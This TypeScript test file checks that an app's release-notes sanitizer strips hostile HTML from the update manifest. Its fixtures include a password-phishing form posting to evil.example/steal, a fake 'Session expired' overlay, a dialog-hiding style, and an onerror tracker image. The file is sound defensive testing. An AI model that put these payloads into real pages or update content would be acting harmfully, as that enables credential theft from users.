import { describe, expect, it } from "vite-plus/test";
import { renderReleaseNotes } from "../features/updates/releaseNotes";

// Release notes come from the update manifest and are not covered by the
// installer signature, so this payload is the attacker-controlled case: a
// password form styled to look like an app prompt, followed by ordinary
// markdown the dialog still has to render.
const notes = [
  "## Highlights",
  "",
  "- Faster startup",
  "- **Bold** and *italic* notes",
  "",
  '<form action="https://evil.example/steal" method="get">',
  '<label>Docker password <input name="password" type="password"></label>',
  '<button type="submit">Continue</button></form>',
  "",
  "<style>.appdialog{display:none}</style>",
  "",
  '<p style="position:fixed;inset:0;background:#fff">Session expired</p>',
  "",
  '<img src="https://evil.example/track.png" alt="tracker" onerror="alert(1)">',
  "",
  "| Platform | Status |",
  "| --- | --- |",
  "| Linux | Ready |",
  "",
  "```sh",
  "sbx version",
  "```",
  "",
  "[release notes](https://example.com/releases)",
].join("\n");

const render = (html: string) => new DOMParser().parseFromString(html, "text/html").body;

describe("release notes sanitizer", () => {
  it("drops forms, form controls, styles and embedded content", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("form")).toBeNull();
    expect(body.querySelector("input")).toBeNull();
    expect(body.querySelector("button")).toBeNull();
    expect(body.querySelector("style")).toBeNull();
    expect(body.querySelector("img")).toBeNull();
    expect(body.querySelector("[style]")).toBeNull();
    expect(body.querySelector("[action]")).toBeNull();
    expect(body.querySelector("[onerror]")).toBeNull();
  });

  it("keeps the markdown the dialog renders", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("h2")?.textContent).toBe("Highlights");
    expect(body.querySelectorAll("ul li")).toHaveLength(2);
    expect(body.querySelector("strong")?.textContent).toBe("Bold");
    expect(body.querySelector("em")?.textContent).toBe("italic");
    expect(body.querySelector("table th")?.textContent).toBe("Platform");
    expect(body.querySelector("pre code")?.textContent).toContain("sbx version");
    expect(body.querySelector("a")?.getAttribute("href")).toBe(
      "https://example.com/releases",
    );
  });

  it("keeps only href, dropping data and aria attributes", () => {
    const hostile = [
      '[release notes](https://example.com/releases)',
      "",
      '<a href="https://example.com/update" data-foo="bar"',
      ' data-backdrop-close="true" aria-label="Open security settings"',
      ' aria-hidden="true">Install now</a>',
      "",
      '<p data-x="javascript:alert(1)" aria-hidden="false">Note</p>',
    ].join("\n");
    const body = render(renderReleaseNotes(hostile));

    const attributes = [...body.querySelectorAll("*")].flatMap((element) =>
      [...element.attributes].map((attribute) => attribute.name),
    );
    expect(
      attributes.filter(
        (name) => name.startsWith("data-") || name.startsWith("aria-"),
      ),
    ).toEqual([]);

    const link = body.querySelector('a[href="https://example.com/update"]');
    expect(link?.getAttribute("href")).toBe("https://example.com/update");
    expect(link?.textContent).toBe("Install now");
  });
});
